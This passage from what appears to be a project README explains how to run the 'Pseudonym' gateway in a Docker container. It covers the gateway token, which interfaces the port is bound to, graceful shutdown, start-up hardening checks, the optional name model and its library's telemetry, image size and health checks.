| `{"fatal":{"name":"…","code":"…"}}`                                                                                                                                                                                                    | Any other error while starting, with the error's name and code (or its stack frames when it has none); for example `{"fatal":{"name":"Error","code":"EADDRINUSE"}}` when the port is already in use (checked 2026-10-14)                                                                                                                                                                                                                                                              | No      |

The plain-`http://` refusal is new since
2026-10-11: a configuration that sets a key with such a URL, Ollama's
included, used to start, and now does not, so that a key never crosses a
network in clear. A host name that merely resolves to this machine does
not count as this machine. With no key set, any `http://` or `https://`
URL is accepted as before.

## Running in a container (Phase 8, 2026-10-10, ADR-046)

Pseudonym can run as a Docker container. The image holds three things:
the compiled gateway, the packages it needs to run, and `package.json`.
It does not hold the tests, the evaluation data (including the held-out
set), the documentation, any `.env` file or the name model. CI checks this
on every build by listing the image's whole filesystem.

**Starting it.** `docker compose up --build` builds the image and starts
it on `http://127.0.0.1:3000/v1`, with the settings from `.env`. Three of
those need care in a container:

- `PSEUDONYM_GATEWAY_TOKEN` must be set (at least 32 characters; clients
  send it as their API key). The container listens on 0.0.0.0, and
  without a token it refuses to start (ADR-052 amendment), unless `.env`
  sets `PSEUDONYM_ALLOW_NO_TOKEN=true`, reasonable only while the port is
  published on loopback.

- `PSEUDONYM_PROVIDER_BASE_URL` must be an address the container can
  reach. `localhost` inside a container is the container itself. For an
  Ollama on the same machine use `http://host.docker.internal:11434/v1`.
  With `PSEUDONYM_PROVIDER_API_KEY` also set, the gateway refuses to start
  with that address: it is plain `http://` and not this machine
  ([Start-up messages](#start-up-messages), the first row).
- `HOST` from `.env` is ignored: the compose file sets `HOST=0.0.0.0`.
  Without compose, a development `.env` passed to `docker run --env-file`
  says `HOST=127.0.0.1`; add `-e HOST=0.0.0.0` after it. The start-up guard
  runs whatever `NODE_ENV` says (ADR-047), unless
  `PSEUDONYM_DISABLE_HARDENING=true`, which a container should never be
  given.

**Who can reach it.** Outside a container, Pseudonym listens on
`127.0.0.1` unless told otherwise, so only programs on the same machine can
reach it. Inside a container that address would make it unreachable even
from the machine it runs on, so the image listens on every interface. What
decides who can reach it is then where Docker publishes the port. The
compose file publishes it on the machine's own loopback (`127.0.0.1:3000`),
which matches running it without Docker. Publish it more widely only when
something in front of it, such as a private network or a proxy with access
control, decides who gets through.

**Who can call it** (since 2026-11-30, ADR-052). Reaching the port is
enough to use the provider's key, unless `PSEUDONYM_GATEWAY_TOKEN` is set.
With it set, every chat request must send `Authorization: Bearer <token>`:
in an OpenAI client, set `apiKey` to the token. A request without it gets a
401 (`invalid_api_key`, "missing or invalid gateway token") before its body
is read, and nothing is sent to the provider. `GET /health` needs no token.
Make one with `openssl rand -hex 16` (32 characters, the minimum). It is one
token for every client, and over plain HTTP it is readable on the network:
anywhere but loopback, put TLS in front. Since 2026-12-24 a container
started without one refuses to start, unless `PSEUDONYM_ALLOW_NO_TOKEN=true`
([Start-up messages](#start-up-messages)).

**Stopping it** (since 2026-11-30, ADR-053). `docker stop`, or Ctrl+C
outside a container, does not cut what is running. The gateway prints
"shutting down on SIGTERM: finishing requests in flight, for at most 8 s",
refuses new connections, finishes the requests and streams already under
way, and exits with code 0. Anything still running after 8 s is cut, and
the exit code is 1; Docker itself would kill it at 10 s. A second Ctrl+C
exits at once. A long stream from a model on a CPU can take minutes, so
stopping during one still cuts it.

**What the container insists on.** It runs as an ordinary user, never as
root. It refuses to start if core dumps are allowed, if a debugger flag is
set, or if it was started without the flag that stops a signal from opening
a debugger; the reasons are the same as for any production start (see the
threat model in the README). The compose file sets the core dump limit to
zero. Without compose, add `--ulimit core=0` to `docker run`.

**Person names.** The name runtime is in the image; the model is not.
To switch names on:

1. Download the model with `npm run fetch:model`.
2. Set `PSEUDONYM_NAMES=true`.
3. Mount the `models` folder read-only at `/app/models`. The compose file
   has the lines for this, commented out.

With names on and no model mounted, the container refuses to start rather
than sending names as written.

**The name library's telemetry.** ONNX Runtime, the library that runs the
model, sends usage statistics to Microsoft by default: the CPU model, a
device ID, and the model's file name and hashes, never your text. It is
loaded only with names on.

- **What Pseudonym ships does not send them.** The container runs Linux,
  where Pseudonym always turns them off before the model loads, and a test
  on the image shows they stay off. The exposure is development on Windows,
  not the product.
- **On Linux this was a bug, now fixed** (2026-10-10).
- **On Windows it is a limitation of the library** (version 1.30.0) that
  Pseudonym cannot fix. The Windows version ignores the off switch, and
  Node has no way to reach the one that works. With names on, Pseudonym
  prints one line at start-up saying so. Your options there: keep names
  off; run the container; or turn Windows' diagnostic-data setting
  (Settings, Privacy & security, Diagnostics & feedback) as low as your
  edition allows. Whether the lowest setting on Windows Home leaves these
  statistics out is not known.
- **Not yet observed on Windows.** It is known from the library's files and
  source, not from watching it send. See the README's threat model, entry
  "Disclosed: a dependency's telemetry".

**How big it is** (measured 2026-10-10, rounded up). A 201 MB download,
594 MB unpacked. About 115 MB of the download (305 MB unpacked) is the
name library, kept so that names can be
switched on without another image; with names off it is never loaded
(ADR-046).

**The health check.** Docker asks `GET /health` every 30 seconds; it
never contacts the AI provider. A container marked healthy is answering
from inside itself; that alone does not prove it can be reached from
outside. Check the published address yourself.
